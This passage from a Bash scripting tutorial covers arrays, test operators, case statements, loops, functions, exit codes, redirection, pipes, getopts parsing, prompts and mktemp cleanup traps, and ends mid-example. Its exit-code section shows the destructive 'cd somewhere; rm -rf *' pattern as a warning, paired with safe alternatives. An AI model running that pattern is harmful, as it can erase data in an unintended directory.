for f in "${fruits[@]}"; do            # ALWAYS this form to loop
  echo "fruit: $f"
done
```

The quoting rule from Section 7 applies double here: `"${arr[@]}"` (quoted, with `@`) gives you every element as a separate, intact word. `${arr[@]}` unquoted re-splits "dragon fruit" into two; `"${arr[*]}"` glues everything into one string.

#### Build Commands as Arrays
This is the killer use case. Instead of building a command in a string (which breaks on spaces and invites injection), build an array and expand it:

```bash
args=(--archive --compress)
if [[ ${DRY_RUN:-0} == 1 ]]; then
  args+=(--dry-run)
fi
args+=("$src_dir/" "$dest:$remote_dir/")
rsync "${args[@]}"
```

Every argument stays exactly as you wrote it, even ones with spaces. Never do `cmd="rsync $opts $src"; $cmd`.

#### Filling an Array from Command Output
```bash
mapfile -t lines < hosts.txt        # One element per line (Bash 4+; also called readarray)
mapfile -t logs < <(find /var/log -name '*.log' -mtime -1)   # From a command (Section 17)

shopt -s nullglob                   # Must come BEFORE the glob; otherwise no matches leaves "*.csv"
files=(*.csv)                       # From a glob: safe with any filename
```

`mapfile` isn't in Bash 3.2; the portable fallback is a `while IFS= read -r` loop that appends (Section 13).

#### Associative Arrays (Bash 4+)
An associative array is a dictionary: string keys mapping to string values. You *must* declare it first with `declare -A`:

```bash
declare -A port=(
  [web]=443
  [ssh]=22
  ["admin panel"]=8443
)
port[db]=5432                           # Add or update
echo "${port[ssh]}"                     # 22
echo "${#port[@]}"                      # 4
for svc in "${!port[@]}"; do            # Keys (in no particular order!)
  printf '%-12s %s\n' "$svc" "${port[$svc]}"
done
if [[ -v port[web] ]]; then echo "web is configured"; fi   # Key exists? (Bash 4.2+)
```

Two caveats: the iteration order isn't sorted or insertion-ordered (pipe through `sort` if it matters), and values are strings only, so you can't nest arrays inside. If you need nested data, that's the Python signal from Section 1.

#### Bash 3.2 Gotcha: Empty Arrays and `set -u`
In Bash older than 4.4 (that includes stock macOS), expanding an empty array under `set -u` is an "unbound variable" error. If your script must support it, guard the expansion: `${arr[@]+"${arr[@]}"}` expands to nothing when `arr` is empty. Ugly, but correct.

> **Try It Yourself (3 mins):**
> ```bash
> mkdir -p /tmp/arr && cd /tmp/arr && touch "one two.txt" three.txt
> files=(*.txt); echo "found ${#files[@]} files"
> for f in "${files[@]}"; do echo "[$f]"; done
> cmd=(ls -l --); cmd+=("${files[@]}"); "${cmd[@]}"
> declare -A ext_count; for f in /etc/*.*; do e="${f##*.}"; ext_count[$e]=$(( ${ext_count[$e]:-0} + 1 )); done
> for e in "${!ext_count[@]}"; do echo "${ext_count[$e]} $e"; done | sort -rn | head -5
> ```

---

### 11. Tests: `[[ ]]` vs. `[ ]` and the Test Operators

Every `if` in Bash runs a command and checks its exit code. "Tests" are just commands designed to succeed or fail based on a condition. There are three of them you'll see, and the choice matters.

#### `[` Is a Command; `[[` Is Syntax
`[` is literally a program (and a builtin) called `[`, also known as `test`. Its last argument must be `]`. Because it's an ordinary command, its arguments go through word splitting and globbing like any other:

```bash
name=""
[ $name = "admin" ]     # ERROR: becomes [ = admin ] -> "unary operator expected"
[ "$name" = "admin" ]   # Correct with [: always quote
[[ $name == admin ]]    # Correct: [[ doesn't split or glob its contents
```

`[[ ... ]]` is a Bash **keyword**, parsed specially. It's safer and more capable:

| Feature | `[ ]` (POSIX `test`) | `[[ ]]` (Bash) |
| :--- | :--- | :--- |
| Unquoted variables safe? | No | Yes (left side) |
| Pattern match | No | `[[ $f == *.txt ]]` |
| Regex match | No | `[[ $v =~ ^[0-9]+$ ]]` |
| Combine conditions | `-a` / `-o` (deprecated, buggy) | `&&`, `\|\|`, `!`, `( )` |
| String `<` / `>` | Must escape (`\<`) or it redirects! | Works |
| Works in `#!/bin/sh` | Yes | No |

**The Pro Enough Rule:** in Bash scripts, use `[[ ]]` for strings and files, and `(( ))` for numbers. Use `[ ]` only in POSIX `sh` scripts.

#### The Operators You'll Actually Use

| Test | True when… |
| :--- | :--- |
| `-z "$s"` / `-n "$s"` | String is empty / not empty |
| `$a == $b` / `$a != $b` | Strings equal / differ (in `[[ ]]`, an unquoted right side is a glob pattern) |
| `$s =~ regex` | String matches an extended regex (captures land in `BASH_REMATCH`) |
| `-e path` | Path exists (anything) |
| `-f path` / `-d path` | Is a regular file / is a directory |
| `-L path` | Is a symbolic link |
| `-r` / `-w` / `-x path` | Readable / writable / executable by you |
| `-s path` | Exists and is not empty |
| `a -nt b` | File `a` is newer than `b` |
| `-v name` | Variable `name` is set (Bash 4.2+) |
| `-t 1` | Standard output is a terminal (Section 25) |
| `(( a < b ))` | Numeric comparison: `< <= > >= == !=` |
| `$a -lt $b` | Numeric in `[ ]`/`[[ ]]`: `-eq -ne -lt -le -gt -ge` |

```bash
[[ -f $config ]] || { echo "missing config: $config" >&2; exit 1; }
[[ $file == *.tar.gz ]] && echo "a tarball"
[[ $answer == [Yy]* ]] && echo "yes-ish"
(( $# >= 2 )) || { echo "usage: $0 SRC DEST" >&2; exit 2; }
```

#### Pattern vs. Literal on the Right of `==`
Inside `[[ ]]`, an *unquoted* right-hand side is a glob pattern, a *quoted* one is a literal string:

```bash
want="*.txt"
[[ notes.txt == $want ]]     # true: pattern match
[[ notes.txt == "$want" ]]   # false: compares with the literal text *.txt
```

#### Regex with `=~`
Put the regex in a variable. Quoting the regex itself turns it into a literal string, which is the most common `=~` bug:

```bash
re='^v([0-9]+)\.([0-9]+)\.([0-9]+)$'
tag="v2.14.3"
if [[ $tag =~ $re ]]; then
  echo "major=${BASH_REMATCH[1]} minor=${BASH_REMATCH[2]} patch=${BASH_REMATCH[3]}"
fi
```

#### Validating Input
This is where tests earn their keep. Check every argument before using it:

```bash
if ! [[ $port =~ ^[1-9][0-9]{0,4}$ ]] || (( port > 65535 )); then
  echo "bad port: $port" >&2
  exit 2
fi
```

Starting with `[1-9]` and capping at 5 digits avoids both the leading-zero octal trap (`080`, `0100000`) and 64-bit integer overflow before `(( ... ))` ever runs.

> **Try It Yourself (2 mins):**
> ```bash
> x=""; [ $x = hi ] ; echo "exit: $?"     # see the error
> [[ $x == hi ]]; echo "exit: $?"          # clean 1
> for v in 42 -3 4.2 abc; do [[ $v =~ ^-?[0-9]+$ ]] && echo "$v int" || echo "$v not"; done
> touch /tmp/old; sleep 1; touch /tmp/new; [[ /tmp/new -nt /tmp/old ]] && echo newer
> ```

---

### 12. Decisions: `if`, `elif` and `case`

#### `if` Runs Commands, Not Expressions
The thing after `if` is a *command*. If it exits 0, the `then` branch runs. Tests are just one kind of command; anything works:

```bash
if [[ -d $dir ]]; then
  echo "exists"
elif [[ -e $dir ]]; then
  echo "exists but isn't a directory" >&2
  exit 1
else
  mkdir -p -- "$dir"
fi

if grep -q '^ERROR' app.log; then echo "errors found"; fi   # Any command works
if ! command -v jq >/dev/null; then echo "please install jq" >&2; exit 1; fi
if ping -c1 -W2 example.com >/dev/null 2>&1; then echo "online"; fi
```

`command -v name` is the reliable way to ask "is this tool installed?" It's a builtin, works in POSIX `sh`, and doesn't have the quirks of `which`.

#### `case`: Matching One Value Against Patterns
When you're comparing one value against several options, `case` is cleaner than a stack of `elif`s. Each branch is a glob pattern and ends with `;;`:

```bash
case "$1" in
  start)            start_service ;;
  stop | halt)      stop_service ;;               # | means "or"
  restart)          stop_service; start_service ;;
  *.tar.gz | *.tgz) tar -xzf "$1" ;;
  [0-9]*)           echo "looks like a number" ;;
  "")               echo "no argument given" >&2; exit 2 ;;
  *)                echo "unknown command: $1" >&2; exit 2 ;;   # The catch-all
esac
```

`case` is also POSIX, fast, and perfect for argument parsing (Section 18) and for matching OS names:

```bash
case "$(uname -s)" in
  Linux)  sed_inplace=(sed -i) ;;
  Darwin) sed_inplace=(sed -i '') ;;
  *)      echo "unsupported OS" >&2; exit 1 ;;
esac
```

#### Short-Circuit One-Liners
For simple guards, `&&` and `||` (Section 15) read well:

```bash
[[ -r $config ]] || die "cannot read $config"
(( verbose )) && echo "verbose mode on"
```

Avoid the `cond && a || b` "ternary" when `a` might fail: if `a` fails, `b` runs too. Use a real `if` for anything with two outcomes.

> **Try It Yourself (3 mins):** Write `ext.sh` that takes a filename and prints "image", "archive", "code" or "unknown" using `case` with patterns like `*.png|*.jpg`, `*.zip|*.tar.gz`, and `*.sh|*.py|*.rs`. Test it with `./ext.sh "My Photo.JPG"`. (Bonus: make it case-insensitive with `shopt -s nocasematch`.)

---

### 13. Loops: `for`, `while read -r`, `until` and C-Style

#### `for` Over a List
```bash
for host in web1 web2 db1; do
  echo "checking $host"
done

for f in ./*.log; do              # Glob: safe with spaces in names
  [[ -e $f ]] || continue         # No matches? the pattern stays literal; skip it
  gzip -- "$f"
done

for arg in "$@"; do echo "arg: $arg"; done
for i in {1..5}; do echo "$i"; done       # Brace expansion: 1 2 3 4 5
```

**Never loop over `$(ls)`**, and never over `$(cat file)`. Both split on every space and glob whatever they find. Use a glob for files and `while read` for lines.

Brace ranges like `{1..5}` are expanded *before* variables, so `{1..$n}` doesn't work. Use the C-style loop for variable ranges.

#### C-Style `for`
```bash
n=5
for (( i = 1; i <= n; i++ )); do
  echo "attempt $i of $n"
done
```

#### `while` and Reading Files Line by Line, Safely
This is *the* idiom for processing text, and every piece of it matters:

```bash
while IFS= read -r line || [[ -n $line ]]; do
  echo "got: $line"
done < input.txt
```

| Piece | Why it's there |
| :--- | :--- |
| `IFS=` | Don't trim leading and trailing whitespace from each line |
| `read -r` | Raw mode: don't treat backslashes as escape characters |
| `\|\| [[ -n $line ]]` | Still process the last line if the file doesn't end with a newline |
| `< input.txt` | Redirect into the *loop*, not via `cat file \|` (Section 17 explains why) |

Splitting fields as you read is just as easy:

```bash
while IFS=: read -r user _ uid _ _ home shell; do
  (( uid >= 1000 )) && echo "$user -> $home ($shell)"
done < /etc/passwd
```

(`_` is a conventional throwaway variable name for fields you don't need.)

#### The "Loop Ate My stdin" Bug
Commands inside a `while read` loop share the loop's standard input. Some of them (notably `ssh`, `ffmpeg`, and anything that prompts) read from it and swallow the rest of your file, so the loop runs once and stops. Fix it by giving the loop its own file descriptor:

```bash
while IFS= read -r -u 3 host; do        # read from fd 3...
  ssh "$host" uptime                    # ...so ssh can't eat the list
done 3< hosts.txt
```

(`ssh -n` and `< /dev/null` on the inner command also work.)

#### `until`, `break` and `continue`: The Retry Loop
`until` runs while its condition *fails*. It's perfect for "wait until the service is up":

```bash
tries=0
until curl -fsS http://localhost:8080/health >/dev/null; do
  tries=$(( tries + 1 ))
  if (( tries >= 10 )); then echo "service never came up" >&2; exit 1; fi
  sleep $(( tries * 2 ))           # simple backoff: 2s, 4s, 6s...
done
echo "healthy after $tries retries"
```

`break` leaves a loop early; `continue` skips to the next iteration. Both take an optional number for nested loops (`break 2`).

> **Try It Yourself (3 mins):**
> ```bash
> printf 'alpha\n  beta  \nback\\slash\nno-newline' > /tmp/lines.txt
> while read line; do echo "[$line]"; done < /tmp/lines.txt                      # broken
> while IFS= read -r line || [[ -n $line ]]; do echo "[$line]"; done < /tmp/lines.txt   # right
> ```
> Compare the two outputs: the first trims spaces, eats the backslash and drops the last line.

---

### 14. Functions: `local`, Return Codes vs. Output, Passing Arrays

Functions are how a 30-line script stays readable at 200 lines. They also behave a little differently from functions in other languages, so it's worth five minutes.

```bash
greet() {
  local name="$1"
  local greeting="${2:-Hello}"
  echo "$greeting, $name!"
}

greet Sam               # Hello, Sam!
greet Alex "Welcome"    # Welcome, Alex!
```

- Define with `name() { ... }`. (The `function name { }` form also works in Bash, but the first is POSIX-compatible and more common.)
- Arguments arrive as `$1`, `$2`, `"$@"` and `$#`, *inside* the function, just like a script.
- Define functions before you call them. Bash reads top to bottom.

#### `local` or Regret It
Variables in Bash are **global by default**, even inside functions. Without `local`, a helper function that uses `i` as a loop counter will silently overwrite the caller's `i`:

```bash
count_files() {
  local dir="$1" n=0 f
  for f in "$dir"/*; do n=$(( n + 1 )); done
  echo "$n"
}
```

Make every function variable `local` unless you specifically mean to set a global. (Remember Caveat 3 from Section 5: declare first, then assign from `$(...)`, so failures aren't hidden.)

#### Returning Things: Exit Codes vs. Output
This is the big mental shift. A Bash function has **two** ways to send something back, and they mean different things:

- **`return N`** sets the exit code, 0–255. It means **success or failure**, not data.
- **Printing to stdout** is how you return *data*. The caller captures it with `$(...)`.

```bash
is_port_open() {               # Answers yes/no -> use the exit code
  local host="$1" port="$2"
  timeout 2 bash -c 'exec 3<>"/dev/tcp/$1/$2"' _ "$host" "$port" 2>/dev/null
}

slugify() {                    # Produces a value -> print it
  local s="${1,,}"             # lowercase (Bash 4+)
  s="${s//[^a-z0-9]/-}"        # anything else becomes a dash
  printf '%s\n' "$s"
}

if is_port_open localhost 22; then echo "ssh is listening"; fi
slug="$(slugify "My Cool Post!")"     # my-cool-post-
```

(`/dev/tcp/host/port` is a Bash feature, not a real file: opening it makes a TCP connection. Handy for health checks on machines without `nc`. Notice how `host` and `port` are passed to the inner `bash -c` as *arguments* (`$1`, `$2`) rather than pasted into the command string; Section 36 explains why that matters. `timeout` is part of GNU coreutils, so it's on Linux but not stock macOS.)

Since stdout is the return channel, **log messages from functions should go to stderr** (`>&2`), or they'll end up mixed into the captured value. This is the source of countless "why does my variable contain the word INFO?" bugs.

```bash
get_version() {
  echo "looking up version..." >&2     # human message -> stderr
  git describe --tags --abbrev=0       # data -> stdout
}
v="$(get_version)"                     # v gets only the tag
```

#### Passing Arrays to Functions
You can't pass an array as a single argument. Two good options:

```bash
# Option 1: expand it into the arguments (works everywhere)
print_all() {
  local item
  for item in "$@"; do echo "- $item"; done
}
print_all "${fruits[@]}"

# Option 2: pass the array's NAME and use a nameref (Bash 4.3+)
add_suffix() {
  local -n arr_ref="$1"       # arr_ref is now an alias for the caller's array
  local i
  for i in "${!arr_ref[@]}"; do arr_ref[i]="${arr_ref[i]}.bak"; done
}
files=(a.txt b.txt)
add_suffix files
echo "${files[@]}"            # a.txt.bak b.txt.bak
```

Option 1 is simpler and is what you'll use most. Namerefs are the clean way for a function to *modify* or *return* an array. Pick a nameref name that's unlikely to clash with the caller's variable name; a nameref pointing at a variable with its own name is a circular reference error.

#### A `main` Function
Larger scripts put the top-level logic in `main` and call it on the last line:

```bash
main() {
  parse_args "$@"
  do_the_work
}
main "$@"
```

This lets you define helpers in any order, keeps variables in `main` local, and means a script that's cut off mid-download won't run half of itself. Part 4's tool uses exactly this structure.

> **Try It Yourself (3 mins):** Write `max()` that prints the largest of its numeric arguments, and `is_even()` that returns 0 or 1. Then:
> ```bash
> m="$(max 3 19 7)"; echo "max is $m"
> is_even 4 && echo "4 is even"; is_even 7 || echo "7 is odd"
> ```

---

### 15. Exit Codes, `$?`, `&&` and `||`

Every command, function and script ends with an **exit code** (also called exit status): a number from 0 to 255. **0 means success. Anything else means failure.** Your script's exit code is how cron, systemd, CI pipelines and other scripts know whether it worked, so it's part of your script's interface.

#### Reading `$?`
`$?` holds the exit code of the most recent command, and it's overwritten by the very next one:

```bash
status=0
grep -q "needle" haystack.txt || status=$?   # || prevents set -e from exiting on 1 or 2
case $status in
  0) echo "found" ;;
  1) echo "not found" ;;
  *) echo "grep error (missing file?)" ;;   # grep uses 2 for real errors
esac
```

Notice the `|| status=$?`: under `set -e` (Section 5), a bare `grep -q` would exit the script on status `1` or `2` before you ever reached `status=$?`. Most of the time you don't need `$?` at all—`if cmd; then` checks it for you and is cleaner.

#### Codes Worth Recognizing

| Code | Usually means |
| :--- | :--- |
| `0` | Success |
| `1` | General failure |
| `2` | Misuse: bad arguments or syntax (many tools use this) |
| `126` | Found the command but it isn't executable (`chmod +x`?) |
| `127` | Command not found (typo, or not on `PATH`) |
| `128 + N` | Killed by signal N: `130` = Ctrl+C (SIGINT), `137` = `kill -9`, `143` = SIGTERM |
| `141` | SIGPIPE: the reader of a pipe went away (Section 5) |

#### Setting Your Script's Exit Code
`exit N` ends the script with code N. Without it, the script exits with the code of the last command it ran, which is sometimes accidentally a failure (a final `[[ -n $x ]] && echo` that was false makes the whole script "fail"). Be explicit:

```bash
die() { echo "error: $*" >&2; exit 1; }
usage_error() { echo "usage: $0 FILE" >&2; exit 2; }

[[ $# -eq 1 ]] || usage_error
[[ -r $1 ]] || die "cannot read $1"
process "$1"
exit 0
```

`die` is a tiny helper that appears in almost every serious script. You'll see a fancier version in Part 4.

#### `&&` and `||`: Chaining on Success and Failure
- `a && b` runs `b` only if `a` succeeded.
- `a || b` runs `b` only if `a` failed.

```bash
mkdir -p build && cd build && cmake ..        # Stop at the first failure
cd "$dir" || exit 1                           # The most important || in Bash
command -v docker >/dev/null || die "docker is required"
grep -q "^$user:" /etc/passwd || useradd "$user"
```

To run several commands on failure, group them with braces (note the spaces and the final semicolon):

```bash
cp "$src" "$dest" || { echo "copy failed" >&2; exit 1; }
```

**Never write `cd somewhere; rm -rf *`.** If `cd` fails, the `rm` runs in whatever directory you were already in. `cd somewhere && rm -rf ./*` or `cd somewhere || exit` is the habit that saves careers.

> **Try It Yourself (2 mins):**
> ```bash
> bash -c 'exit 3'; echo $?
> nosuchcommand; echo $?
> touch /tmp/noexec; /tmp/noexec; echo $?
> sleep 30   # press Ctrl+C, then:
> echo $?
> ```

---

## Part 3: The Everyday Toolbelt

You know the language. This part is the plumbing and the power tools: where output goes, how processes connect, how your script takes arguments, cleans up after itself, runs things in parallel, and borrows the classic Unix text tools to do the heavy lifting.

### 16. Redirection, Here-Docs and Here-Strings

Every process starts with three open **file descriptors** (numbered channels): **0 = stdin** (input), **1 = stdout** (normal output) and **2 = stderr** (errors and messages). Redirection rewires them. The Linux guide's Section 13 introduced the basics; here's the full set you'll use in scripts.

```mermaid
flowchart LR
  IN["stdin (fd 0): keyboard, file, or pipe"] --> P["your script"]
  P --> OUT["stdout (fd 1): data, results"]
  P --> ERR["stderr (fd 2): logs, warnings, errors"]
  OUT --> T["terminal, file, or next command in a pipe"]
  ERR --> T2["terminal or log file"]
```

| Syntax | Effect |
| :--- | :--- |
| `cmd > file` | stdout to `file` (truncates it first) |
| `cmd >> file` | stdout appended to `file` |
| `cmd 2> err.log` | stderr to a file |
| `cmd > all.log 2>&1` | stdout to file, then stderr to *wherever stdout points now* |
| `cmd &> all.log` | Bash shortcut for the line above |
| `cmd >> all.log 2>&1` | Append both (Bash 4 also has `&>>`) |
| `cmd < file` | stdin from a file |
| `cmd > /dev/null 2>&1` | Throw all output away |
| `echo "msg" >&2` | Send your own message to stderr |
| `cmd 2>&1 \| tee run.log` | See output *and* save it |

**Order matters.** Redirections are processed left to right. `cmd > file 2>&1` sends both to the file. `cmd 2>&1 > file` points stderr at the *old* stdout (your terminal) and then moves only stdout to the file. Read `2>&1` as "make fd 2 a copy of whatever fd 1 is right now."

**Why stderr matters in scripts:** stdout is for *data* that another program might consume; stderr is for *humans*. If your script prints "Processing..." to stdout, then `./myscript | jq` breaks. Messages to stderr, results to stdout, always.

#### Redirecting a Whole Block or Script
```bash
{
  echo "report for $(date +%F)"
  df -h
  free -h
} > report.txt                       # One redirect for the whole group

exec >> /var/log/myjob.log 2>&1      # From here on, ALL output goes to the log
exec 3> debug.txt                    # Open fd 3 for writing; use it with >&3
echo "detail" >&3
exec 3>&-                            # Close it
```

`exec` with only redirections (no command) rewires the current shell itself. It's the standard way to make a cron job log everything.

#### Here-Documents: Multi-Line Input
A **here-doc** feeds a block of text to a command's stdin, ending at a marker line you choose:

```bash
cat <<EOF > /etc/myapp/config.ini
# generated by $0 on $(date +%F)
host = $HOST
port = ${PORT:-8080}
EOF
```

Variants that matter:

```bash
cat <<'EOF'            # QUOTED marker: no expansion at all. $HOME stays literally $HOME
Use $HOME and $(date) literally, e.g. in a generated script.
EOF

usage() {
	cat <<-EOF         # <<- strips leading TABS (not spaces!) so you can indent
	Usage: $0 [options] FILE
	EOF
}

ssh web1 bash <<'EOF'  # Run a multi-line script on a remote machine
set -euo pipefail
df -h /
systemctl is-active nginx
EOF
```

The closing marker must be alone on its line with nothing else, not even trailing spaces. That's the cause of most "here-document delimited by end-of-file" warnings. It also means the marker must not appear *inside* the text: if you're writing a here-doc that itself contains `EOF` lines, pick a different marker like `END_OF_SCRIPT`.

#### Here-Strings: One-Line Input
`<<<` feeds a single string to stdin. It's tidier than `echo "$x" | cmd` and doesn't create a pipeline subshell:

```bash
read -r first rest <<< "$line"
grep -c "error" <<< "$log_text"
bc <<< "scale=3; 22/7"
```

> **Try It Yourself (3 mins):**
> ```bash
> ls /etc /nope > /tmp/out.txt 2> /tmp/err.txt; wc -l /tmp/out.txt /tmp/err.txt
> ls /etc /nope 2>&1 > /tmp/both.txt | wc -l    # which stream went where?
> name=Sam
> cat <<EOF
> Hi $name, today is $(date +%A).
> EOF
> cat <<'EOF'
> Hi $name, nothing expands here.
> EOF
> ```

---

### 17. Pipes, `PIPESTATUS`, Process Substitution and Subshells

#### Pipes Run in Parallel, in Subshells
`a | b | c` starts all three commands *at the same time*, connecting each one's stdout to the next one's stdin. Each part of the pipeline runs in its own **subshell**: a separate copy of the shell process. That one fact explains the most famous Bash bug:

```bash
count=0
printf 'a\nb\nc\n' | while read -r line; do
  count=$(( count + 1 ))
done
echo "$count"      # 0 !!  The loop ran in a subshell; its count died with it
```

Fix it by feeding the loop with a redirect or process substitution, so the loop runs in the main shell:

```bash
count=0
while read -r line; do count=$(( count + 1 )); done < <(printf 'a\nb\nc\n')
echo "$count"      # 3
```

(Bash 4.2+ also has `shopt -s lastpipe`, which runs the last segment of a pipeline in the current shell when job control is off, as it is in scripts.)

#### `PIPESTATUS`: Every Exit Code in a Pipeline
`$?` after a pipeline only reports the *last* command. `PIPESTATUS` is an array with all of them, and like `$?`, you must read it immediately:

```bash
curl -fsS https://example.com/data.csv | grep -v '^#' | sort > clean.csv
codes=("${PIPESTATUS[@]}")
echo "curl=${codes[0]} grep=${codes[1]} sort=${codes[2]}"
```

With `set -o pipefail` (Section 5), the pipeline fails if any part fails, which is usually all you need. `PIPESTATUS` is for when you need to know *which* part.

#### Process Substitution: `<( )` and `>( )`
`<(cmd)` runs a command and hands you a *filename* (something like `/dev/fd/63`) that reads its output. Anywhere a command wants a file, you can give it a live command instead:

```bash
diff <(sort old.txt) <(sort new.txt)                 # Compare two sorted outputs
comm -13 <(sort allowed.txt) <(sort seen.txt)        # Lines only in seen.txt
while IFS= read -r f; do echo "$f"; done < <(find . -name '*.md')
tar -czf - src/ | tee >(sha256sum > backup.sha256) > backup.tar.gz   # >( ) writes
```

It's Bash-only (not POSIX `sh`), and it's one of the features that makes Bash worth choosing over `sh`. One caveat with `>(...)`: it runs **asynchronously**, so Bash doesn't wait for `sha256sum` to finish writing `backup.sha256` before starting the next command. If the next line reads `backup.sha256`, call `wait` (Bash 4.4+) or run `sha256sum backup.tar.gz > backup.sha256` in a separate step.

#### Subshells `( )` vs. Groups `{ }`
Both group commands, but they're very different:

```mermaid
flowchart LR
  S["Main shell: dir=/home/sam, x=1"] --> A["( cd /tmp; x=2 ) runs in a CHILD copy"]
  A --> R1["Back in main: still /home/sam, x is still 1"]
  S --> B["{ cd /tmp; x=2; } runs in the SAME shell"]
  B --> R2["Back in main: now in /tmp, x is 2"]
```

```bash
( cd build && make )          # Subshell: the cd doesn't leak out. Great for "go there, do that"
{ echo "header"; cat body; } > page.txt   # Group: same shell, one redirect. Note "; }"
```

Use `( )` when you want isolation (a temporary `cd`, temporary `set +e`, or variables you don't want to leak). Use `{ }` when you just want to treat several commands as one for a redirect or an `||`. Subshells cost a `fork`, so avoid them in tight loops.

> **Try It Yourself (3 mins):**
> ```bash
> false | true; echo "status=$? all=${PIPESTATUS[*]}"
> x=1; ( x=2 ); echo "after subshell x=$x"; { x=3; }; echo "after group x=$x"
> diff <(printf '1\n2\n3\n') <(printf '1\n3\n4\n')
> pwd; (cd /tmp && pwd); pwd
> ```

---

### 18. Argument Parsing: `$@` vs. `$*`, `shift`, `getopts` and Long Options

A script that takes arguments is a tool other people can use. A script with `--help` is a tool other people *will* use.

#### `$@` vs. `$*`

| Form | Result for args `a` and `b c` |
| :--- | :--- |
| `"$@"` | Two words: `a`, `b c` (exactly as given; use this) |
| `"$*"` | One word: `a b c` (joined with the first character of `IFS`; good for messages) |
| `$@` / `$*` unquoted | Three words: `a`, `b`, `c` (re-split; almost always a bug) |

#### `shift`: Consuming Arguments
`shift` drops `$1` and moves everything down one (`$2` becomes `$1`). `shift 2` drops two. A simple positional script:

```bash
[[ $# -ge 2 ]] || { echo "usage: $0 ACTION FILE..." >&2; exit 2; }
action="$1"; shift
for file in "$@"; do              # Everything after the action
  echo "$action -> $file"
done
```

#### `getopts`: Short Options, the Built-In Way
`getopts` is a builtin that parses `-v`, `-o file` and bundles like `-vn`. A colon after a letter means "takes a value"; a leading colon means "let me handle errors myself":

```bash
verbose=0 dry_run=0 output=""
while getopts ':hvno:' opt; do
  case $opt in
    h) usage; exit 0 ;;
    v) verbose=1 ;;
    n) dry_run=1 ;;
    o) output="$OPTARG" ;;
    :) echo "option -$OPTARG needs a value" >&2; exit 2 ;;
    \?) echo "unknown option: -$OPTARG" >&2; exit 2 ;;
  esac
done
shift $(( OPTIND - 1 ))           # Now "$@" is just the non-option arguments
```

`getopts` is POSIX and robust, but it only does short options. (`getopt`, without the `s`, is an external program that does long options too, but the GNU and BSD/macOS versions behave differently, so it's a portability trap.)

#### The Long-Options Pattern
For `--output FILE`, `--output=FILE` and `--dry-run`, the common, portable approach is a hand-written `while`/`case` loop:

```bash
while (( $# > 0 )); do
  case $1 in
    -h | --help)    usage; exit 0 ;;
    -n | --dry-run) dry_run=1; shift ;;
    -o | --output)  [[ $# -ge 2 ]] || die "$1 needs a value"; output="$2"; shift 2 ;;
    --output=*)     output="${1#*=}"; shift ;;
    --)             shift; break ;;          # End of options: everything after is a filename
    -*)             die "unknown option: $1" ;;
    *)              break ;;                 # First non-option argument
  esac
done
files=("$@")
```

The `--` convention matters: it's how users pass a filename that starts with a dash (`./tool -- -weird-name.txt`). Your script should honor it, and should use it when calling other tools (`rm -- "$f"`, Section 36).

#### Write a `usage` Function
```bash
usage() {
  cat <<EOF
Usage: ${0##*/} [-v] [-n] [-o FILE] INPUT...

Convert INPUT files and write the result to FILE (default: stdout).

  -o, --output FILE   write here instead of stdout
  -n, --dry-run       show what would happen
  -v, --verbose       more logging
  -h, --help          show this help
EOF
}
```

Print help to stdout and exit 0 when asked with `-h`; print a one-line hint to stderr and exit 2 when the user gets it wrong.

> **Try It Yourself (4 mins):** Paste the `getopts` loop into `opts.sh` (with a one-line `usage() { echo "usage: opts.sh [-hvn] [-o FILE] ARGS"; }` above it), add `echo "v=$verbose n=$dry_run o=$output rest=$*"` at the end, and try `./opts.sh -vn -o out.txt a "b c"`, `./opts.sh -o`, and `./opts.sh -x`.

---

### 19. Reading Input and Prompts

Scripts that ask questions are great for humans and terrible for automation, so do both: accept flags for everything, and prompt only when something's missing *and* a human is there.

```bash
read -r -p "Project name: " project              # Prompt and read one line
read -r -s -p "API token: " token; echo          # -s: don't echo (passwords, tokens)
read -r -t 10 -p "Continue? [y/N] " ans || ans=n # -t: time out after 10 s
read -r -n 1 -p "Press any key..." _             # -n 1: one character, no Enter
read -r -a words <<< "split these words"         # -a: into an array
```

#### Confirming Dangerous Actions
```bash
confirm() {
  local reply
  read -r -p "$1 [y/N] " reply
  [[ $reply == [Yy] || $reply == [Yy][Ee][Ss] ]]
}

confirm "Delete 42 old backups?" || { echo "aborted"; exit 1; }
```

Default to **No** (capital `N` in `[y/N]` is the convention for "this is the default"). Let `--yes` or `-y` skip the prompt for automation.

#### Is a Human There?
`[[ -t 0 ]]` is true when stdin is a terminal. Under cron, CI or a pipe, it's false, and a `read` would hang or read garbage:

```bash
if [[ -z ${DEPLOY_ENV:-} ]]; then
  if [[ -t 0 ]]; then
    read -r -p "Deploy to which environment? " DEPLOY_ENV
  else
    echo "DEPLOY_ENV is required when not running interactively" >&2
    exit 2
  fi
fi
```

#### Menus with `select`
`select` builds a numbered menu for you; it's old but handy for internal tools:

```bash
PS3="Pick an environment: "
select env in dev staging prod quit; do
  case $env in
    quit) exit 0 ;;
    "")   echo "invalid choice" ;;
    *)    echo "deploying to $env"; break ;;
  esac
done
```

#### Reading from stdin or a File
Good Unix tools read a file if given one, or stdin if not. `cat` already understands `-` as "stdin", so one default does it:

```bash
input="${1:--}"          # Default to "-", meaning stdin
while IFS= read -r line; do
  printf '%s\n' "${line^^}"
done < <(cat -- "$input")
```

> [!CAUTION]
> **`read -s` hides a password from the screen, not from the system.** Once it's in a variable, don't `echo` it, don't pass it as a command-line argument (visible in `ps`), and turn off `set -x` around it (Section 36).

> **Try It Yourself (2 mins):** Write `confirm.sh` with the `confirm` function above. Run it normally, then run `echo y | ./confirm.sh` and `./confirm.sh < /dev/null`. What happens in each case, and how would you add a `--yes` flag?

---

### 20. Traps and Cleanup with `mktemp`

Scripts create temp files, take locks, start background processes and leave things half-done. A **trap** tells Bash: "whatever happens, run this code when X occurs." It's how a script cleans up after itself even when it fails or someone hits Ctrl+C.

#### Safe Temporary Files: `mktemp`
Never invent temp file names like `/tmp/myscript.tmp` or `/tmp/out.$$`. They're predictable, which means two copies of your script collide, and on a shared machine another user can pre-create that path as a symlink to something you own (Section 36). `mktemp` creates a unique file (or directory with `-d`) that only you can read:

```bash
tmp_file="$(mktemp)"                     # e.g. /tmp/tmp.k3J9xQ2a
work_dir="$(mktemp -d)"                  # A private scratch directory
out="$(mktemp "$dest/.partial.XXXXXX")"  # Template: X's become random characters
```

#### The `EXIT` Trap: Cleanup That Always Runs
```bash
#!/usr/bin/env bash
set -euo pipefail

work_dir="$(mktemp -d)"
cleanup() {
  rm -rf -- "$work_dir"
}
trap cleanup EXIT                 # Runs on normal exit, on exit 1, and after set -e fires

curl -fsSL https://example.com/release.tar.gz -o "$work_dir/r.tgz"
tar -xzf "$work_dir/r.tgz" -C "$work_dir"
